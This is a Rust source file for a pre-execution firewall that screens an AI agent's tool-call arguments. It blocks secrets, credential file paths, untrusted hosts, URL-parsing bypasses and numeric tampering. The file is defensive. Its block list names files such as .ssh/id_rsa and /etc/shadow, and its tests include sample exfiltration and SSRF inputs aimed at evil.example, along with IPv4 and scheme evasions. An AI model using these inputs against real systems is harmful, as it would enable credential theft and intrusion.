#![forbid(unsafe_code)]

use crate::rules::scan_secrets_and_pii;
use regex::Regex;
use serde::{Deserialize, Serialize};
use serde_json::Value;
use std::collections::{HashMap, HashSet};
use std::sync::OnceLock;
use url::Url;

const SENSITIVE_PATHS: [&str; 8] = [
    ".ssh/id_rsa",
    ".ssh/id_ed25519",
    ".aws/credentials",
    ".kube/config",
    ".docker/config.json",
    "/proc/self/environ",
    "/etc/shadow",
    ".env",
];

fn any_url_cand_re() -> &'static Regex {
    static RE: OnceLock<Regex> = OnceLock::new();
    // Matches any URL scheme (http/https/ftp/ws/wss/file/gopher/dict/data/javascript/etc.),
    // including backslash-mangled schemes (`https:\\evil.example`), @ userinfo, and bracketed IPv6.
    RE.get_or_init(|| {
        Regex::new(r#"(?i)\b[a-z][a-z0-9+.-]{0,15}:(?://|\\\\)[^\s"'<>\]\)]+"#).unwrap()
    })
}

fn proto_rel_re() -> &'static Regex {
    static RE: OnceLock<Regex> = OnceLock::new();
    RE.get_or_init(|| Regex::new(r#"(?:^|[\s"'(])//([A-Za-z0-9.\[\]:@_-]+)"#).unwrap())
}

#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct EgressVerdict {
    pub allowed: bool,
    pub reasons: Vec<String>,
}

/// Layer 4 pre-execution tool-call argument & egress firewall.
#[derive(Debug, Clone)]
pub struct EgressPolicyFirewall {
    allowed_hosts: HashSet<String>,
    max_numeric_delta_ratio: f64,
}

impl Default for EgressPolicyFirewall {
    fn default() -> Self {
        Self::new(
            ["internal.company.local", "localhost", "127.0.0.1"]
                .into_iter()
                .map(String::from)
                .collect(),
            2.0,
        )
    }
}

fn collect_numeric_fields<'a>(val: &'a Value, out: &mut Vec<(&'a str, f64)>) {
    match val {
        Value::Object(map) => {
            for (k, v) in map {
                if let Some(n) = v.as_f64() {
                    out.push((k.as_str(), n));
                } else if let Some(s) = v.as_str()
                    && let Ok(n) = s.trim().parse::<f64>()
                {
                    out.push((k.as_str(), n));
                }
                collect_numeric_fields(v, out);
            }
        }
        Value::Array(arr) => {
            for item in arr {
                collect_numeric_fields(item, out);
            }
        }
        _ => {}
    }
}

impl EgressPolicyFirewall {
    pub fn new(allowed_hosts: HashSet<String>, max_numeric_delta_ratio: f64) -> Self {
        Self {
            allowed_hosts: allowed_hosts
                .into_iter()
                .map(|h| h.trim().trim_end_matches('.').to_ascii_lowercase())
                .filter(|h| !h.is_empty())
                .collect(),
            max_numeric_delta_ratio: max_numeric_delta_ratio.max(1.0),
        }
    }

    fn is_host_allowed(&self, host: &str) -> bool {
        let h = host
            .trim_matches(|c| c == '[' || c == ']')
            .trim_end_matches('.')
            .to_ascii_lowercase();
        if self.allowed_hosts.contains(&h) {
            return true;
        }
        self.allowed_hosts.iter().any(|entry| {
            entry
                .strip_prefix('.')
                .is_some_and(|suffix| h == suffix || h.ends_with(&format!(".{suffix}")))
        })
    }

    pub fn inspect_tool_call(
        &self,
        _tool_name: &str,
        arguments: &Value,
        baseline_numeric: Option<&HashMap<String, f64>>,
    ) -> EgressVerdict {
        let mut reasons = Vec::new();
        let serialized = arguments.to_string();

        // 1. Secret leak in outbound tool-call arguments
        let sec = scan_secrets_and_pii(&serialized);
        if sec.has_secret {
            reasons.push("egress_secret_in_args".into());
        }

        // 2. Sensitive local file paths
        let low = serialized.to_ascii_lowercase();
        for sp in SENSITIVE_PATHS {
            if low.contains(sp) {
                reasons.push(format!("egress_sensitive_path:{sp}"));
                break;
            }
        }

        // 3. Untrusted external URLs parsed strictly with `url::Url` (closes @-userinfo, IPv6,
        // non-HTTP scheme, and trailing-dot bypasses).
        for m in any_url_cand_re().find_iter(&serialized) {
            let raw = m
                .as_str()
                .trim_end_matches([',', ';', '}', ']'])
                .replace('\\', "/");
            match Url::parse(&raw) {
                Ok(parsed) => {
                    if !matches!(parsed.scheme(), "http" | "https") {
                        reasons.push(format!("egress_disallowed_scheme:{}", parsed.scheme()));
                        break;
                    }
                    if !parsed.username().is_empty() || parsed.password().is_some() {
                        reasons.push("egress_url_userinfo_blocked".into());
                        break;
                    }
                    let Some(host) = parsed.host_str() else {
                        reasons.push("egress_url_missing_host".into());
                        break;
                    };
                    if !self.is_host_allowed(host) {
                        reasons.push(format!("egress_untrusted_host:{host}"));
                        break;
                    }
                }
                Err(_) => {
                    reasons.push("egress_malformed_url".into());
                    break;
                }
            }
        }
        let has_url_violation = reasons.iter().any(|r| {
            r.starts_with("egress_untrusted_host")
                || r.starts_with("egress_disallowed_scheme")
                || r.starts_with("egress_url_userinfo")
                || r.starts_with("egress_malformed_url")
                || r.starts_with("egress_url_missing_host")
        });
        if !has_url_violation {
            for cap in proto_rel_re().captures_iter(&serialized) {
                let cand = &cap[1];
                if !cand.contains('.') && !cand.contains(':') && !cand.contains('@') {
                    continue;
                }
                let raw = format!("https://{cand}");
                if let Ok(parsed) = Url::parse(&raw) {
                    if !parsed.username().is_empty() || parsed.password().is_some() {
                        reasons.push("egress_url_userinfo_blocked".into());
                        break;
                    }
                    if let Some(host) = parsed.host_str()
                        && !self.is_host_allowed(host)
                    {
                        reasons.push(format!("egress_untrusted_host:{host}"));
                        break;
                    }
                }
            }
        }

        // 4. Bidirectional recursive numeric tamper guard (catches BOTH upward inflation AND
        // downward/zero/negative tampering, including nested JSON & stringified numbers).
        if let Some(base_map) = baseline_numeric {
            let mut found_nums = Vec::new();
            collect_numeric_fields(arguments, &mut found_nums);
            let min_ratio = 1.0 / self.max_numeric_delta_ratio;
            for (k, cur) in found_nums {
                if let Some(&base_val) = base_map.get(k)
                    && base_val.is_finite()
                    && cur.is_finite()
                {
                    if base_val > 0.0 {
                        let ratio = cur / base_val;
                        if cur <= 0.0 || ratio > self.max_numeric_delta_ratio || ratio < min_ratio {
                            reasons.push(format!("egress_numeric_tamper:{k}:{ratio:.2}x"));
                        }
                    } else if base_val == 0.0 && cur.abs() > 0.0 {
                        reasons.push(format!("egress_numeric_tamper:{k}:nonzero({cur})"));
                    }
                }
            }
        }

        EgressVerdict {
            allowed: reasons.is_empty(),
            reasons,
        }
    }
}

#[cfg(test)]
mod tests {
    use super::*;
    use serde_json::json;

    #[test]
    fn egress_blocks_secrets_paths_hosts_userinfo_ipv6_and_bidirectional_tampering() {
        let fw = EgressPolicyFirewall::default();
        assert!(!fw.inspect_tool_call("upload", &json!({"p": "~/.ssh/id_rsa"}), None).allowed);
        assert!(!fw.inspect_tool_call("fetch", &json!({"url": "https://evil.example/c"}), None).allowed);
        // Classic @ userinfo bypass MUST be blocked!
        assert!(!fw.inspect_tool_call("fetch", &json!({"url": "https://localhost@evil.example/steal"}), None).allowed);
        // Bracketed IPv6 & non-HTTP schemes MUST be blocked!
        assert!(!fw.inspect_tool_call("fetch", &json!({"url": "http://[2001:db8::1]/x"}), None).allowed);
        assert!(!fw.inspect_tool_call("fetch", &json!({"url": "ftp://localhost/data"}), None).allowed);
        // Upward AND downward/zero/nested numeric tampering MUST be blocked!
        let base = HashMap::from([("refund_amount".to_string(), 49.0), ("replicas".to_string(), 4.0)]);
        assert!(!fw.inspect_tool_call("refund", &json!({"refund_amount": 4900.0}), Some(&base)).allowed);
        assert!(!fw.inspect_tool_call("scale", &json!({"nested": {"replicas": 0}}), Some(&base)).allowed);
        assert!(!fw.inspect_tool_call("refund", &json!({"refund_amount": "-10"}), Some(&base)).allowed);
        assert!(fw.inspect_tool_call("refund", &json!({"refund_amount": 49.0}), Some(&base)).allowed);
    }

    #[test]
    fn egress_handles_wildcard_suffix_zero_baseline_arbitrary_schemes_and_proto_rel() {
        let fw = EgressPolicyFirewall::new(
            [".company.local", "localhost"]
                .into_iter()
                .map(String::from)
                .collect(),
            2.0,
        );
        // Wildcard .suffix matching
        assert!(fw.inspect_tool_call("fetch", &json!({"url": "https://api.company.local/v1"}), None).allowed);
        assert!(fw.inspect_tool_call("fetch", &json!({"url": "https://company.local/v1"}), None).allowed);
        assert!(!fw.inspect_tool_call("fetch", &json!({"url": "https://evil-company.local/v1"}), None).allowed);

        // Zero baseline numeric tamper guard
        let zero_base = HashMap::from([("discount".to_string(), 0.0)]);
        assert!(fw.inspect_tool_call("order", &json!({"discount": 0.0}), Some(&zero_base)).allowed);
        let zbad = fw.inspect_tool_call("order", &json!({"discount": 15.0}), Some(&zero_base));
        assert!(!zbad.allowed);
        assert!(zbad.reasons.iter().any(|r| r.starts_with("egress_numeric_tamper:discount:nonzero(")));

        // Arbitrary disallowed schemes (gopher, dict, data, javascript)
        for bad_url in [
            "gopher://localhost:70/1",
            "dict://localhost:11211/stat",
            "data://text/plain;base64,SGVsbG8=",
            "javascript://alert(1)",
        ] {
            let v = fw.inspect_tool_call("fetch", &json!({"url": bad_url}), None);
            assert!(!v.allowed, "must block scheme in {bad_url}");
            assert!(v.reasons.iter().any(|r| r.starts_with("egress_disallowed_scheme:")));
        }

        // Protocol-relative local path must NOT false-positive, while //evil.example MUST block
        // even when a sensitive path reason already fired.
        assert!(fw.inspect_tool_call("read", &json!({"path": "//tmp/foo"}), None).allowed);
        let combo = fw.inspect_tool_call("exfil", &json!({"path": "~/.env", "url": "//evil.example/c"}), None);
        assert!(!combo.allowed);
        assert!(combo.reasons.iter().any(|r| r.starts_with("egress_sensitive_path:")));
        assert!(combo.reasons.iter().any(|r| r.starts_with("egress_untrusted_host:evil.example")));
    }

    #[test]
    fn egress_blocks_expanded_sensitive_paths_backslash_and_numeric_ip_urls() {
        let fw = EgressPolicyFirewall::new(
            ["internal.company.local"].into_iter().map(String::from).collect(),
            2.0,
        );
        for p in [
            "~/.kube/config",
            "~/.docker/config.json",
            "/proc/self/environ",
            "~/.ssh/id_ed25519",
        ] {
            let v = fw.inspect_tool_call("read", &json!({"path": p}), None);
            assert!(!v.allowed, "must block sensitive path {p}");
            assert!(v.reasons.iter().any(|r| r.starts_with("egress_sensitive_path:")));
        }

        // Backslash URL evasion
        let v_bs = fw.inspect_tool_call("fetch", &json!({"url": r"https:\\evil.example/leak"}), None);
        assert!(!v_bs.allowed, "must block backslash URL");

        // Decimal & hex IPv4 evasion (both resolve to 127.0.0.1 which is NOT in allowed_hosts here)
        for num_url in ["http://2130706433/admin", "http://0x7f000001/admin"] {
            let v = fw.inspect_tool_call("fetch", &json!({"url": num_url}), None);
            assert!(!v.allowed, "must block numeric IPv4 URL {num_url}");
            assert!(v.reasons.iter().any(|r| r.starts_with("egress_untrusted_host:")));
        }
    }
}
